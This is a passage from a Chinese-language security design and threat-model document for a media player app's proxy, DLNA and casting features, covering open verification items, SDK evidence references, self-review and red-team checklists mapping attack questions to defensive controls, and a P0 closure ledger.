| P0 | `XmlPullParser` 对 DTD/外部实体的默认行为 | X-09/INV-13 | 恶意样本实测 | 拒绝；无文件/网络 |
| P0 | 当前 libsmb2 pin 的 CVE-2025-57632 覆盖 | X-10/K-38 | 对照上游修复、回归与 ASan/UBSan PDU 验证 | 无越界 |
| P0 | `--disable-network` 与 RTSP/RTMP 裁决 | K-16/X-11 | 架构/构建 Spike | 书面裁决 |
| P0 | HAP 签名 vs LGPL 重链接 | X-11/K-40 | 法务/构建 | 书面方案 |
| P1 | AVPlayer 自定义 CA/pinning | X-07 | 官方/实测 | 能力结论 |
| P1 | `setWindowPrivacyMode` 对 PiP/投屏/多窗口影响 | X-03/C-09/C-17 | 真机 | 不黑屏接收端；遮罩正确 |
| P1 | Cast+ IP 不可预知，代理能否按 IP allowlist | C-12 | 真机抓包 | 只 token 即可；不绑 IP |
| P1 | L-18 LAN IP/多网卡/IPv6 选择 | L-18 | 真机 | 绑定正确；不可达蜂窝 |
| P1 | 是否在产品中启用触觉（`VIBRATE` 已核实存在：system_grant/normal、since 7） | X-01/T-08 | SDK 26 `PermissionDefinitions.json` + 产品决策 | 启用则声明，否则移除 |
| P1 | systemShare 对沙箱 URI 授权边界 | X-12/G-18 | 真机 | 不越权 |
| P1 | 自定义 scheme 抢注行为 | X-12 | 多应用 | 可接受/改用 App Linking |
| P2 | IPv6 SSDP/组播支持 | X-09 | 真机 | 默认关闭可接受 |
| P2 | 自签 TLS 投屏接收端兼容 | C-12 | 设备矩阵 | 默认 HTTP + token |
| P2 | 诊断包 PII 残留 | T-08/X-06 | 解包扫描 | 0 命中 |
| P2 | 16KB 页与安全库对齐 | K-39 | 真机 | 不崩溃 |

## 11. 参考与证据

- 本机 SDK（API 26.0.0.105）：
  - `E:\Program Files\Huawei\DevEco Studio\sdk\default\openharmony\ets\api\@ohos.net.networkSecurity.d.ts`（`isCleartextPermitted` @18、`verifyCertChain` @26）
  - `...\ets\api\@ohos.net.socket.d.ts`（`constructTCPSocketServerInstance` @10、`TCPSocketServer.listen` @10）
  - `...\ets\api\@ohos.security.asset.d.ts`（`add/query` @11、`batchAdd` @26）
  - `...\ets\api\@ohos.xml.d.ts`（`ParseOptions.supportDoctype`）
  - `...\native\sysroot\usr\include\multimedia\player_framework\native_averrors.h`（`AV_ERR_IO_CLEARTEXT_NOT_PERMITTED=5411012`）
  - `...\native\sysroot\usr\include\multimedia\av_session\native_avsession_errors.h`（`AV_SESSION_ERR_CODE_CAST_CONTROL_IO_CLEARTEXT_NOT_PERMITTED=6612007`）
  - `...\toolchains\lib\PermissionDefinitions.json`（`PRIVACY_WINDOW`/`STORE_PERSISTENT_DATA`/`FILE_ACCESS_PERSIST` since 9/11/11）
  - `...\toolchains\configcheck\configSchema_rich.json`（`cleartextTraffic`/`securityConfig.domainSettings`）
- 项目内：`docs/research/README.md`、`00-feature-inventory.md`、01–13 域文档（尤其 05/07/08/09/11/12/13）。
- 官方/上游：华为开发者联盟网络与安全、AVSession/AVCast、PiP、后台任务文档；FFmpeg `https://ffmpeg.org/security.html`；curl `https://curl.se/docs/security.html`；libsmb2 release/CVE-2025-57632；OWASP ASVS/Testing Guide（方法参考，非项目承诺）。
- 说明：CVE/API 随版本变化；本文记录 2026-11-10 的检索结果，发布前必须在 pin 版本上重跑 NVD/OSV/SBOM。

## 12. 自审、红队抽样与 review 记录

### 12.1 自审 pass 1（完备性/准确性，2026-11-10）

- 完备性：X-13/X-14 两个主责 ID 均有威胁模型、测试用例、残余风险；13 个域文档全部在 6.1 有交叉引用；90/91/92/94 在 6.2–6.4 给出输入。
- 准确性：逐条核对本机 SDK：`5411012`、`6612007`、`isCleartextPermitted` @18、`verifyCertChain` @26、`TCPSocketServer` @10、`Asset.add` @11、`supportDoctype` 字段、权限 since；未核实项均标“待验证”。
- 安全：STRIDE 覆盖 S/T/R/I/D/E；代理/DLNA/投屏/凭据/日志/TLS/深链/供应链/媒体解析/外壳/测试设施均有威胁行；每条有预防/检测/残余。
- 发现并修正：初稿把“token 校验”写成路由后；改为 INV-02“先校验后路由”。初稿漏 IPv4-mapped IPv6/十进制 IP；补入 4.1.4。初稿未区分 Range 块 8MB 与写块 256KB；补 F-11。初稿威胁/不变量 ID 与功能 ID（T-xx/S-xx）冲突，已统一改为 TH-xx/INV-xx。
- 未完成：D 级证据、独立 review、真实 fuzz 运行。

### 12.2 自审 pass 2（红队抽查 30 项）

| # | 抽查 ID | 攻击问题 | 回答（证据位置） | 结论 |
|---:|---|---|---|---|
| 1 | C-12 | 同网段无 token 能否拉流？ | 4.1.2/INV-02/SEC-002 | 通过 |
| 2 | C-12 | token 能否从日志拿？ | INV-04/4.1.7/SEC-004 | 通过 |
| 3 | C-12 | 路径穿越能否读 `/etc/passwd`？ | 4.1.5/INV-08/SEC-015 | 通过 |
| 4 | C-12 | DNS rebinding 能否打内网？ | 4.1.4/INV-07/SEC-052 | 通过 |
| 5 | X-08 | 302 到内网？ | 4.1.4/INV-06/SEC-014 | 通过 |
| 6 | X-08 | 无 Range 支持如何？ | 4.1.6/200 全量+并发限制 | 通过（待实现确认） |
| 7 | X-08 | 4GB+ 文件溢出？ | 4.1.6/64 位/SEC-017 | 通过 |
| 8 | X-08 | 代理是否绑 0.0.0.0？ | INV-01/4.1.1；L-18 已改文档为具体 LAN IP（F-04） | 文档已改；代码/真机未验收（G-E5） |
| 9 | X-09 | XXE 读文件？ | 4.3/INV-12/SEC-021 | 通过 |
| 10 | X-09 | SSDP 放大？ | 4.3/INV-14/SEC-027 | 通过 |
| 11 | X-09 | LOCATION 到元数据？ | 4.3/INV-13/SEC-025 | 通过 |
| 12 | N-10 | 恶意设备名 UI 注入？ | 4.3/SEC-029 | 通过 |
| 13 | C-05 | mediaUri 泄露路径？ | 4.2/INV-15/SEC-031 | 通过 |
| 14 | C-05 | HLS 分片绕过 token？ | 4.2/F-12/SEC-034 | 通过（需实现） |
| 15 | C-12 | 结束投屏仍可拉流？ | INV-11/SEC-020 | 通过 |
| 16 | C-12 | 接收端重放？ | TH-21/SEC-033 | 残余接受 |
| 17 | X-05 | 密码进 URL？ | 4.4/INV-16/SEC-038 | 通过 |
| 18 | X-05 | 卸载后凭据残留？ | INV-16/TH-27/SEC-037 | 通过（默认） |
| 19 | X-06 | 日志含 token？ | 4.4/INV-17/SEC-039 | 通过 |
| 20 | X-06 | 诊断包含文件名？ | 4.4/TH-33/SEC-040 | 通过（默认不导出） |
| 21 | X-07 | HTTP 远程绕过？ | 4.4/INV-18/SEC-045 | 通过 |
| 22 | X-07 | API20 无明文错误码？ | 4.4/SEC-050 | 通过（应用层） |
| 23 | X-12 | `file://` 深链读文件？ | 4.5/INV-19/SEC-053 | 通过 |
| 24 | X-12 | 双重编码绕过？ | 4.5/SEC-054 | 通过 |
| 25 | G-27 | `wantParam` 注入？ | TH-49/SEC-053..056 | 通过 |
| 26 | X-11 | FFmpeg GPL 混入？ | 4.7/INV-20/SEC-079 | 通过（CI） |
| 27 | X-10 | SMB1/guest/NTLMv1？ | 4.7/11 X-10 | 通过（配置） |
| 28 | K-26 | 畸形 MP4 OOM？ | 4.6/SEC-061 | 通过（上限） |
| 29 | S-13 | TTML XXE？ | 4.6/SEC-064 | 通过 |
| 30 | T-15 | Release 后门？ | 4.8/INV-21/SEC-075 | 通过（扫描） |

结论：30 项中 27 项在文档级有对应设计控制（不是“已验证”）；F-04（代理绑定）、F-09（触觉权限）的文档口径已回填，代码/真机证据未闭环；token 会话内重放为残余接受。**红队抽查与作者自审都不替代独立 review；本文不产生“已安全/已通过”结论；安全/合规为条件通过（文档级），未通过真机渗透/供应链/法务。** 本轮独立审核（见 `docs/REVIEWS.md`）新增的 P0 证据项与关闭台账如下。

### 12.2.1 P0 关闭台账（本轮独立审核回填）

| P0 | 状态 | 关闭证据/缺口 |
|---|---|---|
| 无真机 D 安全验收（代理/DLNA/投屏/锁屏） | **未关闭** | 需 DEV-02..07 + 同 LAN PC + Cast+/DLNA 接收端；见 REVIEWS RV-P0-04 |
| `domainSettings` IP/动态 LAN | **未关闭** | SEC-045/046/050 API20/26 真机抓包；未通过前 LAN 明文功能不可用 |
| 当前 libsmb2 pin 的 CVE-2025-57632 覆盖 | **未关闭** | 源码锁定与上游修复已核对，回归与 ASan/UBSan PDU fuzz 待验。SMB 保持禁用。[G-E2 门禁](../GATES.md) |
| XmlPullParser DTD/实体行为 | **未关闭** | 恶意样本实测；已加预扫描，仍需证据 |
| FFmpeg network/RTSP | **范围已裁决，证据未关闭** | M2 不构建 net；CVE-2026-107696 + 重定向/超时/fuzz 证据待补 |
| HAP 签名 vs LGPL 重链接 | **未关闭** | 法务书面结论 + 源码/对象/构建脚本/HAP 重打包说明 |
| ArkTS 代理吞吐/并发 | **未关闭** | 4K 60Mbps 真机；native server Spike；PB-CAST-03 |
| 独立安全 review/渗透 | **部分执行** | 本轮文档级独立审核已执行；真机渗透仍未执行 |

### 12.3 独立 review 清单（本轮已执行文档级审核；真机项待执行）

1. 逐条核对 4.1–4.8 的常量与 11/09/08/07/92 是否已对齐（F-01..F-13）。
2. 用本机 SDK 复核 `VIBRATE` 是否在产品中启用/声明（存在性已核实）、`supportDoctype` 行为、`TCPSocketServer` 权限/错误码。
3. 审阅 SEC-001..080 的可执行性（是否真的能断言）。
4. 审阅代理状态机与 token 生命周期（并发/崩溃/网络切换）。
5. 审阅 DLNA 恶意样本与 SSRF 矩阵是否遗漏（IPv6、DNS、HTTP/2？）。
6. 审阅投屏 HLS 重写/密钥 URI/DLNA header。
7. 审阅供应链 pin/CVE/许可证结论与 12 章一致性。
8. 审阅“个人使用”边界是否被写成安全豁免。
9. 审阅 90/91/92/94 输入是否可落地。
10. 出具 P0/P1/P2 清单并回填 `docs/REVIEWS.md`。

### 12.4 本轮新增/修正记录

| 日期 | 版本 | 变更 |
|---|---|---|
| 2026-11-10 | v1.0 | 初稿：X-13/X-14；13 域交叉引用；INV-01..INV-22；TH-01..TH-52；SEC-001..080；F-01..F-13；90/91/92/94 输入；残余风险 R-01..R-18；自审 2 轮+红队 30 项 |
| 2026-11-10 | v1.2 | 文档级修订：libsmb2 6.3 改为“宣称修复、覆盖未验证、SMB 禁用直到 G-E2”；代理 TTL 2h/空闲 90s/路径 `/s/...`/并发常量唯一源；G-T1/G-T2/G-T3/G-T10 门禁 OPEN；安全/合规统一为条件通过（文档级），未通过真机渗透/供应链/法务 |

---

**下一步**：先关闭仍 OPEN 的证据门禁（G-E1..G-E9/G-T1..G-T10；F-04/F-09 文档已修，代码/真机证据仍 OPEN），再执行独立安全 review 与 M1.5 真机渗透；在此之前，任何“代理/DLNA/投屏已安全”的对外表述都不得使用。
